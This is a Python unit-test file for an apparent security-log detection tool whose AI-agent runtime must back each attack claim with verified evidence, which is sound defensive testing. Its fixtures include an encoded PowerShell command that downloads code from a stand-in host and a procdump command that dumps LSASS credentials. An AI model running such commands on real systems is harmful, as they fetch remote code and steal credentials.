"""Iterative queries, exact field provenance, business alternatives and fallback."""

from base64 import b64encode
from contextlib import redirect_stderr
from dataclasses import replace
from io import StringIO
import json
from pathlib import Path
from tempfile import TemporaryDirectory
import unittest
from unittest.mock import patch

from tracespec.agent import AgentRuntime
from tracespec.agent.client import ReplayClient, RunBudget
from tracespec.agent.index import SceneIndex
from tracespec.agent.protocol import validate_decision
from tracespec.agent.verifier import verify_claim
from tracespec.contest import predict, run_contest
from tracespec.evidence.ledger import EvidenceLedger
from tracespec.evidence.provenance import CaseEvidence
from tracespec.telemetry.events import JsonlAdapter, load_events, timestamp


ROOT = Path(__file__).resolve().parents[2]


def fixture():
    return json.loads((ROOT / "data/agent_replay.json").read_text(encoding="utf-8"))


class RuntimeTests(unittest.TestCase):
    def setUp(self):
        self.events = load_events([ROOT / "data/agent_demo.jsonl"])

    def review(self, responses=None, events=None, *, rows=24, baseline=None, steps=3):
        runtime = AgentRuntime(ReplayClient(responses if responses is not None else fixture()),
                               max_cases=1, max_steps=steps, max_rows=rows)
        index = SceneIndex()
        try:
            for event in events or self.events:
                index.add(event)
            baseline = baseline or {"ta_physical_ids": {}, "physical_id_set": []}
            index.finalize(baseline["physical_id_set"])
            with redirect_stderr(StringIO()):
                prediction = runtime.review_scene(index, baseline, "demo")
            return prediction, runtime.reports[-1]
        finally:
            index.close()

    def test_replayed_two_queries_and_verified_promotion(self):
        prediction, audit = self.review()
        self.assertEqual(prediction, {"ta_physical_ids": {"TA0002": ["P1"]}, "physical_id_set": ["N1", "P1", "W1"]})
        case = audit["cases"][0]
        self.assertEqual([q["tool"] for q in case["queries"]], ["file_history", "process_activity"])
        self.assertEqual(case["rejections"], [])
        claim = audit["evidence"]["claims"][0]
        self.assertEqual(claim["verification_query_ids"], ["L0001:Q1", "L0001:Q2"])
        self.assertTrue(all(ref["raw_path"] for ref in claim["field_evidence"][0]))
        self.assertEqual(claim["proof"]["model_assessment"], "attack")

    def test_business_and_unresolved_never_promote(self):
        for assessment in ("business", "unresolved"):
            responses = fixture()
            responses[-1]["assessment"] = assessment
            prediction, audit = self.review(responses)
            self.assertEqual(prediction["physical_id_set"], [])
            self.assertFalse(audit["cases"][0]["accepted"][0]["promoted"])

    def test_attack_with_plausible_business_explanation_is_blocked(self):
        responses = fixture()
        responses[-1]["hypotheses"][1]["status"] = "plausible"
        prediction, audit = self.review(responses)
        self.assertEqual(prediction["physical_id_set"], [])
        self.assertIn("business_explanation_unresolved", audit["cases"][0]["rejections"])

    def test_invented_or_altered_field_value_rejected(self):
        for mutation in ("value", "query", "record"):
            responses = fixture()
            ref = responses[-1]["claims"][0]["fields"][0]
            if mutation == "value": ref["value"] = "INVENTED-HOST"
            elif mutation == "query": ref["query_id"] = "OTHER:Q1"
            else: responses[-1]["claims"][0]["record_ids"][0] = "invented"
            prediction, audit = self.review(responses)
            self.assertEqual(prediction["physical_id_set"], [])
            self.assertTrue(audit["cases"][0]["rejections"])

    def test_unseen_query_anchor_and_shell_tool_are_rejected(self):
        for tool, anchor in (("process_activity", "P1"), ("execute_shell", "W1")):
            response = fixture()[0]
            response["next_query"] = {"tool": tool, "anchor_record_id": anchor}
            prediction, audit = self.review([response])
            self.assertEqual(prediction["physical_id_set"], [])
            self.assertEqual(audit["cases"][0]["queries"], [])

    def test_duplicate_query_and_last_step_query_stop(self):
        responses = fixture()
        responses[1] = responses[0]
        _, audit = self.review(responses)
        self.assertIn("duplicate_query", audit["cases"][0]["rejections"])
        _, audit = self.review(steps=1)
        self.assertIn("case_query_budget_exhausted", audit["cases"][0]["rejections"])

    def test_truncation_missing_network_and_pid_reuse_cannot_promote(self):
        prediction, audit = self.review(rows=1)
        self.assertEqual(prediction["physical_id_set"], [])
        for variant in ("missing_network", "reused_instance", "ended"):
            events = self.events
            if variant == "missing_network":
                events = [event for event in events if event.kind != "network"]
            elif variant == "reused_instance":
                process = events[1]
                events = events + [replace(process, record_id="P2", time=timestamp("2026-10-01T08:59:50Z"))]
            else:
                events = events + [replace(events[1], record_id="END", kind="process_end",
                                          time=timestamp("2026-10-01T09:00:12Z"))]
            prediction, audit = self.review(events=events)
            self.assertEqual(prediction["physical_id_set"], [])

    def test_global_allocation_reserves_slots_for_later_scenes(self):
        client = ReplayClient([])
        client.budget = RunBudget(max_calls=64)
        runtime = AgentRuntime(client)
        self.assertEqual(runtime.allocate_cases(21), 1)
        client.budget.calls = 64
        self.assertEqual(runtime.allocate_cases(1), 0)

    def test_missing_config_disables_model_and_leaves_baseline(self):
        with redirect_stderr(StringIO()):
            self.assertIsNone(AgentRuntime.from_env({}))
        baseline = {"ta_physical_ids": {"TA0005": ["W1"]}, "physical_id_set": ["W1"]}
        response = fixture()[0]
        response["next_query"] = None
        response["assessment"] = "business"
        prediction, audit = self.review([response], baseline=baseline)
        self.assertEqual(prediction, baseline)
        self.assertEqual(audit["evidence"]["claims"][0]["predicate"], "rule_selected_observation")

    def test_audit_path_cannot_write_inside_input_or_answer(self):
        with TemporaryDirectory() as directory:
            root = Path(directory)
            runtime = AgentRuntime(ReplayClient([]), audit_root=root / "answers" / "audit")
            with redirect_stderr(StringIO()):
                runtime.check_audit_path(root / "inputs", root / "answers")
            self.assertIsNone(runtime.audit_root)

    def test_index_failure_does_not_erase_baseline(self):
        row = ("selected", "data/ecar.json", 1, {"hostname":"app", "timestamp_ms":1000,
               "object":"PROCESS", "action":"CREATE", "properties":{"image_path":"powershell.exe",
               "command_line":"powershell.exe -enc QQ=="}})
        runtime = AgentRuntime(ReplayClient([]))
        def detector(rows):
            list(rows)
            return {"TA0002": [(1, "selected")]}
        with (patch("tracespec.contest.runner.detect_records", side_effect=detector),
              patch("tracespec.agent.index.SceneIndex.add", side_effect=OSError("disk full")),
              redirect_stderr(StringIO())):
            result = predict([row], {"selected"}, agent=runtime)
        self.assertEqual(result["physical_id_set"], ["selected"])

    def test_replay_exhaustion_preserves_baseline(self):
        baseline = {"ta_physical_ids": {"TA0005": ["W1"]}, "physical_id_set": ["W1"]}
        prediction, audit = self.review([], baseline=baseline)
        self.assertEqual(prediction, baseline)
        self.assertIn("replay_exhausted", audit["cases"][0]["rejections"])

    def test_masking_required_support_withdraws_accepted_agent_claim(self):
        index = SceneIndex()
        try:
            for event in self.events: index.add(event)
            index.finalize([])
            anchor = self.events[0]
            case = CaseEvidence("L0001", anchor)
            case.observe("L0001:Q1", self.events[:2])
            case.observe("L0001:Q2", self.events[1:])
            ledger = EvidenceLedger([event.record_id for event in self.events], require_field_evidence=True)
            claim, _ = verify_claim(fixture()[-1]["claims"][0], case,
                                    {event.record_id: event for event in self.events}, index, ledger, [])
            self.assertEqual(ledger.invalidate("N1"), [claim.claim_id])
            self.assertEqual(claim.status, "withdrawn")
        finally:
            index.close()

    def test_oversized_log_text_is_not_sent_as_truncated_scalar(self):
        events = [replace(event, attrs={**event.attrs, "command": "injected" * 5000})
                  if event.record_id == "P1" else event for event in self.events]
        prediction, audit = self.review(events=events)
        self.assertEqual(prediction["physical_id_set"], [])

    def template_check(self, rows, predicate):
        adapter = JsonlAdapter()
        events = [adapter.normalize(raw, ROOT / "data/template_test.jsonl", i, json.dumps(raw))
                  for i, raw in enumerate(rows, 1)]
        index = SceneIndex()
        try:
            for event in events: index.add(event)
            index.finalize([])
            case = CaseEvidence("L0001", events[0])
            case.observe("L0001:Q1", events[1:])
            fields = []
            from tracespec.telemetry.events import KEYS
            for i, event in enumerate(events):
                for name in sorted(KEYS):
                    try:
                        ref = case.reference(event, name, None if i == 0 else "L0001:Q1")
                    except ValueError:
                        continue
                    fields.append({"record_id": ref.record_id, "field": name,
                                   "value": ref.value, "query_id": ref.query_id})
            return verify_claim({"predicate": predicate, "record_ids": [event.record_id for event in events],
                                 "fields": fields}, case, {event.record_id:event for event in events},
                                index, EvidenceLedger([event.record_id for event in events]), [])
        finally:
            index.close()

    def test_encoded_routine_command_does_not_pass_attack_template(self):
        def rows(command):
            code = b64encode(command.encode("utf-16-le")).decode()
            return [{"id":"P", "at":"2026-10-01T09:00:00Z", "kind":"process", "host":"app",
                     "boot_id":"boot", "process_key":"instance", "image":"powershell.exe",
                     "command":"powershell.exe -enc " + code},
                    {"id":"N", "at":"2026-10-01T09:00:02Z", "kind":"network", "host":"app",
                     "boot_id":"boot", "process_key":"instance", "destination":"198.51.100.1"}]
        with self.assertRaisesRegex(Exception, "behavior_template_not_supported"):
            self.template_check(rows("Get-Date"), "encoded_execution")
        claim, tactic = self.template_check(rows("(New-Object Net.WebClient).DownloadString('https://example.invalid/x')"),
                                          "encoded_execution")
        self.assertEqual(tactic, "TA0002")
        self.assertEqual(claim.predicate, "encoded_execution")

    def test_credential_dump_requires_same_instance_and_dump_artifact(self):
        rows = [{"id":"P", "at":"2026-10-01T09:00:00Z", "kind":"process", "host":"app",
                 "boot_id":"boot", "process_key":"instance", "image":"procdump.exe",
                 "command":"procdump.exe -ma lsass.exe C:/Temp/lsass.dmp"},
                {"id":"W", "at":"2026-10-01T09:00:02Z", "kind":"file_write", "host":"app",
                 "boot_id":"boot", "process_key":"instance", "path":"C:/Temp/lsass.dmp"}]
        self.assertEqual(self.template_check(rows, "credential_dump")[1], "TA0006")
        original_path = rows[1]["path"]
        rows[1]["path"] = "C:/Temp/unrelated.dmp"
        with self.assertRaisesRegex(Exception, "behavior_template_not_supported"):
            self.template_check(rows, "credential_dump")
        rows[1]["path"] = original_path
        rows[1]["process_key"] = "unrelated"
        with self.assertRaisesRegex(Exception, "behavior_template_not_supported"):
            self.template_check(rows, "credential_dump")

    def test_session_origin_requires_unique_success_before_activity(self):
        rows = [{"id":"L", "at":"2026-10-01T09:00:00Z", "kind":"login", "host":"app",
                 "boot_id":"boot", "session":"s", "source":"ws", "account":"alice", "outcome":"success"},
                {"id":"P", "at":"2026-10-01T09:00:02Z", "kind":"process", "host":"app",
                 "boot_id":"boot", "session":"s", "account":"alice"}]
        self.assertIsNone(self.template_check(rows, "session_origin")[1])
        rows[1]["account"] = "different"
        with self.assertRaisesRegex(Exception, "behavior_template_not_supported"):
            self.template_check(rows, "session_origin")

    def test_disallowed_field_constants_cannot_support_a_claim(self):
        events = [replace(event, field_paths={**event.field_paths, "host": None}) for event in self.events]
        prediction, audit = self.review(events=events)
        self.assertEqual(prediction["physical_id_set"], [])
        self.assertIn("claim_field_not_raw_evidence", audit["cases"][0]["rejections"])

    def test_model_declaring_business_does_not_remove_baseline(self):
        decision = fixture()[0]
        decision.update(next_query=None, assessment="business")
        row = ("selected", "data/ecar.json", 1, {"hostname":"app", "timestamp_ms":1000,
               "object":"PROCESS", "action":"CREATE", "properties":{"image_path":"powershell.exe",
               "command_line":"powershell.exe -enc QQ=="}})
        runtime = AgentRuntime(ReplayClient([decision]), max_cases=1)
        def detector(rows):
            list(rows)
            return {"TA0002": [(1, "selected")]}
        with redirect_stderr(StringIO()), patch("tracespec.contest.runner.detect_records", side_effect=detector):
            prediction = predict([row], {"selected"}, agent=runtime)
        self.assertIn("selected", prediction["physical_id_set"])

    def test_contest_end_to_end_keeps_exact_output_contract_with_agent(self):
        with TemporaryDirectory() as directory:
            root = Path(directory)
            scene = root / "inputs" / "case"
            source = scene / "data" / "ecar.json"
            source.parent.mkdir(parents=True)
            rows = [
                {"hostname":"DEMO01","boot_id":"B1","timestamp_ms":1790845200000,
                 "object":"FILE","action":"CREATE","properties":{"file_path":"C:/Temp/support.ps1"}},
                {"hostname":"DEMO01","boot_id":"B1","timestamp_ms":1790845210000,
                 "object":"PROCESS","action":"CREATE","objectID":"launched-instance",
                 "properties":{"image_path":"powershell.exe","command_line":"powershell.exe -File C:/Temp/support.ps1"}},
                {"hostname":"DEMO01","boot_id":"B1","timestamp_ms":1790845215000,
                 "object":"FLOW","action":"CONNECT","actorID":"launched-instance",
                 "properties":{"dst_ip":"198.51.100.20","dst_port":443}},
            ]
            # Use the actual canonical demo timestamps, preserving expected replay fields.
            for row, event in zip(rows, self.events): row["timestamp_ms"] = event.time.timestamp() * 1000
            source.write_text("\n".join(json.dumps(row) for row in rows), encoding="utf-8")
            (scene / "Label_Index.json").write_text(json.dumps({rid:{"filepath":"data/ecar.json","linenumber":i}
                         for i,rid in enumerate(("W1","P1","N1"),1)}), encoding="utf-8")
            (scene / "Label.json").write_text("not usable labels", encoding="utf-8")
            runtime = AgentRuntime(ReplayClient(fixture()), max_cases=1)
            with patch("tracespec.contest.runner.detect_records", side_effect=lambda rows: (list(rows), {})[1]), redirect_stderr(StringIO()):
                self.assertEqual(run_contest(scene.parent, root / "answers", agent=runtime), 0)
            result = json.loads((root / "answers/case/predict.json").read_bytes())
            self.assertEqual(result["physical_id_set"], ["N1", "P1", "W1"])
            self.assertEqual(set(result), {"ta_physical_ids", "physical_id_set"})
            self.assertEqual((root / "answers/done.txt").read_bytes(), b"")
            self.assertEqual(len(list((root / "answers").rglob("*.json"))), 1)


if __name__ == "__main__":
    unittest.main()
